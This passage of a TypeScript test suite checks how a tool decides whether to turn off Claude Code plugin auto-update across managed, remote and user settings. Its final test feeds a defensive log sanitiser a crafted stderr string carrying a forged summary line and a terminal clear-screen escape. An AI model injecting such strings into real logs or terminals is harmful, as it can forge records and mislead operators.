    // Fails on: the env choice in readManaged (claude.ts): the file's DISABLE_AUTOUPDATER=1 was merged into a selected profile, so the lane judged the pass off while Claude Code kept updating.
    const shared = mdm({ [SYS]: { env: { DISABLE_AUTOUPDATER: "0" } } }, { [MANAGED]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }) });
    expect((await shared.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
    const other = mdm({ [SYS]: { model: "m" } }, { [MANAGED]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }) });
    expect((await other.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
    // With no profile the file is the selected source and its env counts.
    const file = mdm({}, { [MANAGED]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }) });
    expect((await file.go()).rows[0]).not.toContain("auto-update");
  });

  test("a user settings.json or known_marketplaces.json that exists and cannot be read or parsed fails the part: only a missing file is absent", async () => {
    // Fails on: the strict reads in autoUpdate (claude.ts): an unreadable settings.json read as {} missed a user autoUpdate:true, a broken known_marketplaces.json counted no marketplace as on.
    const fresh = (o: Parameters<typeof world>[0] extends infer W ? Partial<W> : never) => world({ ...behind, files: { [KNOWN]: onKnown }, ...o });
    const set = fresh({ deny: [SETTINGS], files: { [KNOWN]: onKnown, [SETTINGS]: "{}" } });
    const r = await set.go();
    expect(r.rows[0]).toEndWith("; auto-update unknown (settings.json not readable)");
    expect(r.failed).toContain("plugin:.claude-example:autoupdate");
    const kn = fresh({ deny: [KNOWN] });
    expect((await kn.go()).rows[0]).toEndWith("; auto-update unknown (known_marketplaces.json not readable)");
    const bad = fresh({ files: { [KNOWN]: "{not json" } });
    expect((await bad.go()).rows[0]).toEndWith("; auto-update unknown (known_marketplaces.json not readable)");
    // A blank file is an empty document, not an unreadable one.
    const blank = fresh({ files: { [KNOWN]: onKnown, [SETTINGS]: "\n" } });
    expect((await blank.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
    const list = fresh({ files: { [KNOWN]: "[]" } });
    expect((await list.go()).rows[0]).toEndWith("; auto-update unknown (known_marketplaces.json not readable)");
  });

  test("a cached remote settings file in the profile that sets a policy key is unknown: server-managed settings outrank everything and are not read", async () => {
    // Fails on: the remote-settings.json check in autoUpdate (claude.ts): a cached server policy was ignored and the row said off.
    const REMOTE = `${PROF}/remote-settings.json`;
    const part = async (files: Record<string, string>, deny: string[] = []) => (await world({ ...behind, deny, files: { [KNOWN]: onKnown, ...files } }).go()).rows[0];
    expect(await part({ [REMOTE]: JSON.stringify({ model: "m" }) })).toEndWith("; auto-update unknown (remote managed settings present, not read)");
    expect(await part({ [REMOTE]: "{not json" })).toEndWith("; auto-update unknown (remote-settings.json not readable)");
    expect(await part({ [REMOTE]: "{}" }, [REMOTE])).toEndWith("; auto-update unknown (remote-settings.json not readable)");
    // An empty cache or none is no policy.
    expect(await part({ [REMOTE]: "{}" })).toEndWith("; auto-update turned off: third-mkt");
    expect(await part({})).toEndWith("; auto-update turned off: third-mkt");
  });

  test("a marketplace entry of a later managed file replaces the earlier one whole, and a drop-in's env merges per variable", async () => {
    // Fails on: the merge in readManaged (claude.ts): an entry merged field by field kept the earlier autoUpdate true (locked FAILED), an env block replaced whole lost DISABLE_AUTOUPDATER.
    const DROP = "/managed.test/managed-settings.d";
    const whole = world({ ...behind, envExtra: { managedDropIn: DROP }, dirs: { [DROP]: ["10-a.json"] }, files: { [KNOWN]: onKnown, [MANAGED]: JSON.stringify(mkOn(true)), [`${DROP}/10-a.json`]: JSON.stringify({ extraKnownMarketplaces: { "third-mkt": { source: { source: "github", repo: "example-other/plugins" } } } }) } });
    expect((await whole.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
    const envs = world({ ...behind, envExtra: { managedDropIn: DROP }, dirs: { [DROP]: ["10-a.json"] }, files: { [KNOWN]: onKnown, [MANAGED]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }), [`${DROP}/10-a.json`]: JSON.stringify({ env: { OTHER: "x" } }) } });
    expect((await envs.go()).rows[0]).not.toContain("auto-update");
  });

  test("a managed env value outranks the user's for the same variable", async () => {
    // Fails on: the spread order of the two env blocks in autoUpdatePassOn (claude.ts): the user's DISABLE_AUTOUPDATER=1 won over the managed 0.
    const w = world({ ...behind, files: { [KNOWN]: onKnown, [SETTINGS]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }), [MANAGED]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "0" } }) } });
    expect((await w.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });
  test("an env var counts as set the way Claude Code reads it: 1, true, yes, on in any casing for the boolean ones; any non-empty value for DISABLE_NONESSENTIAL_TRAFFIC", async () => {
    // Fails on: envOn and envPresent in autoUpdatePassOn (claude.ts): "no" or "2" turned the pass off, and a "0" traffic flag did not.
    const passOff = async (env: Record<string, string>) => {
      const w = world({ ...behind, files: { [KNOWN]: onKnown, [SETTINGS]: JSON.stringify({ env }) } });
      return !(await w.go()).rows[0]!.includes("auto-update");
    };
    expect(await passOff({ DISABLE_AUTOUPDATER: "YES" })).toBe(true);
    expect(await passOff({ DISABLE_UPDATES: "on" })).toBe(true);
    expect(await passOff({ DISABLE_AUTOUPDATER: "no" })).toBe(false);
    expect(await passOff({ DISABLE_AUTOUPDATER: "2" })).toBe(false);
    expect(await passOff({ DISABLE_AUTOUPDATER: "0" })).toBe(false);
    expect(await passOff({ CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC: "0" })).toBe(true);
    expect(await passOff({ CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC: "" })).toBe(false);
    expect(await passOff({ DISABLE_AUTOUPDATER: "1", FORCE_AUTOUPDATE_PLUGINS: "no" })).toBe(true);
    expect(await passOff({ DISABLE_AUTOUPDATER: "1", FORCE_AUTOUPDATE_PLUGINS: "yes" })).toBe(false);
  });

  test("a settings.json that is not JSON fails the part and nothing is written", async () => {
    // Fails on: the `!userSettings` check in autoUpdate (claude.ts): a broken settings.json read as empty and rewritten over.
    const w = world({ ...behind, files: { [KNOWN]: onKnown, [SETTINGS]: "{not json" } });
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update unknown (settings.json not readable)");
    expect(w.files.get(SETTINGS)).toBe("{not json");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(true);
  });

  test("a write that fails leaves the marketplace on: a FAILED part and a log line, not 'turned off'", async () => {
    // Fails on: the catch in the write of autoUpdate (claude.ts): a failed write reported as turned off.
    const w = world({ ...behind, failWrite: KNOWN, files: { [KNOWN]: onKnown } });
    const r = await w.go();
    expect(r.rows[0]).toContain("auto-update on: third-mkt FAILED (could not turn it off)");
    expect(r.rows[0]).not.toContain("turned off");
    expect(r.failed).toContain("plugin:.claude-example:autoupdate:third-mkt");
    expect(w.log.some((l) => l.includes(`could not write ${KNOWN} (`))).toBe(true);
  });

  test("a run that is stopping reports the marketplace on and writes nothing", async () => {
    // Fails on: the env.stopping() check before the write in autoUpdate (claude.ts): a stopping run rewrote the profile.
    const w = world({ ...behind, stopping: true, files: { [KNOWN]: onKnown } });
    const before = w.files.get(KNOWN);
    const r = await w.go();
    expect(r.rows[0]).toContain("auto-update on: third-mkt (stopping)");
    expect(w.files.get(KNOWN)).toBe(before);
  });

  test("the claude step of a real run lists the managed-settings.d directory strictly: a missing one is empty, an unreadable one fails the part", async () => {
    // Fails on: the listDirStrict wiring in pluginsStep (run-steps.ts): the lane given no lister reads every drop-in directory as unreadable.
    const files = new Map([[`${PROF}/plugins/installed_plugins.json`, installed([{ id: "a@own-mkt", version: "1.0.0" }])]]);
    const lane = async (list: (p: string) => Promise<string[] | undefined>) => {
      const fs = { home: HOME, isExecutable: async () => true, readFile: async (p: string) => files.get(p), readState: async (p: string) => files.get(p), listDirStrict: list, writeFile: async () => {} };
      const rt = { cfg: { stateDir: STATE, claudeCode: "claude", claudePlugins: { profiles: [PROF], ownOwners: [], review: true }, caps: {} }, opts: {}, dryRun: true, log: [] as string[], x: async () => ({ rc: 0, out: "", err: "" }), step: async (_k: string, _n: string, f: () => Promise<void>) => f(), fs, host: "hosta", notify: async () => {}, r: {}, fresh: { note: () => {} }, record: { add: async () => {} } };
      return pluginsStep(rt as never);
    };
    if (process.platform !== "darwin" && process.platform !== "linux") return;
    expect(((await lane(async () => []))?.failed ?? []).filter((f) => f.endsWith("autoupdate"))).toEqual([]);
    expect(((await lane(async () => undefined))?.failed ?? []).filter((f) => f.endsWith("autoupdate"))).toHaveLength(1);
  });

  test("the claude step of a real run reads the macOS system and per-user profiles through plistJson (macOS only: elsewhere the test returns at once)", async () => {
    // Fails on: the plistJson wiring in pluginsStep (run-steps.ts): a present profile read as not readable, so no marketplace was named.
    if (process.platform !== "darwin") return;
    const PLIST = "/Library/Managed Preferences/com.anthropic.claudecode.plist";
    const files = new Map([
      [`${PROF}/plugins/installed_plugins.json`, installed([{ id: "ext@third-mkt", version: "1.0.0" }])],
      [KNOWN, known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } })],
      [PLIST, "bplist00"],
    ]);
    const fs = { home: HOME, isExecutable: async () => true, readFile: async (p: string) => files.get(p), readState: async (p: string) => files.get(p), listDirStrict: async () => [], plistJson: async (p: string) => (p === PLIST ? mkOn(true) : undefined), writeFile: async () => {} };
    const rt = { cfg: { stateDir: STATE, claudeCode: "claude", claudePlugins: { profiles: [PROF], ownOwners: [], review: true }, caps: {} }, opts: {}, dryRun: true, log: [] as string[], x: async () => ({ rc: 0, out: "", err: "" }), step: async (_k: string, _n: string, f: () => Promise<void>) => f(), fs, host: "hosta", notify: async () => {}, r: {}, fresh: { note: () => {} }, record: { add: async () => {} } };
    expect((await pluginsStep(rt as never))?.failed).toContain("plugin:.claude-example:autoupdate:third-mkt");
    // The per-user profile path is wired too: the lock comes only from the profile of the user running the test.
    const USER_PLIST = `/Library/Managed Preferences/${userInfo().username}/com.anthropic.claudecode.plist`;
    files.delete(PLIST);
    files.set(USER_PLIST, "bplist00");
    fs.plistJson = async (p: string) => (p === USER_PLIST ? mkOn(true) : undefined);
    expect((await pluginsStep(rt as never))?.failed).toContain("plugin:.claude-example:autoupdate:third-mkt");
  });

  test("with review off the lane reports only: the marketplace stays on", async () => {
    // Fails on: the cfg.review check before the write in autoUpdate (claude.ts): report-only mode changed a profile.
    const w = world({ ...behind, review: false, files: { [KNOWN]: known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } }) } });
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update on: third-mkt (report only)");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(true);
  });
});

describe("the last stderr line of a failed git ls-remote", () => {
  test("is logged on one line, without control characters", async () => {
    // Fails on: the raw last stderr line in latestOf's log line (claude.ts).
    const w = world({
      dryRun: true,
      plugins: [{ id: "ext@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "ext", source: { source: "url", url: "https://example.test/ext.git" } }] },
    });
    const base = w.env.x;
    w.env.x = async (argv, eo) => (argv[0] === "git" && argv[1] === "ls-remote" ? { rc: 128, out: "", err: "fatal: x\u0085=== hosta summary ===\u2028\u009b2J (y)" } : base(argv, eo));
    const r = await w.go();
    const line = w.log.find((l) => l.includes("git ls-remote https://example.test/ext.git"));
    expect(line).toBeDefined();
    expect(/[\u0000-\u001f\u007f-\u009f\u2028\u2029]/.test(line!)).toBe(false);
    expect(r.rows).toEqual([".claude-example: 0 current; ext@third-mkt FAILED (git ls-remote rc=128: fatal: x === hosta summary === 2J [y])"]);
  });
});
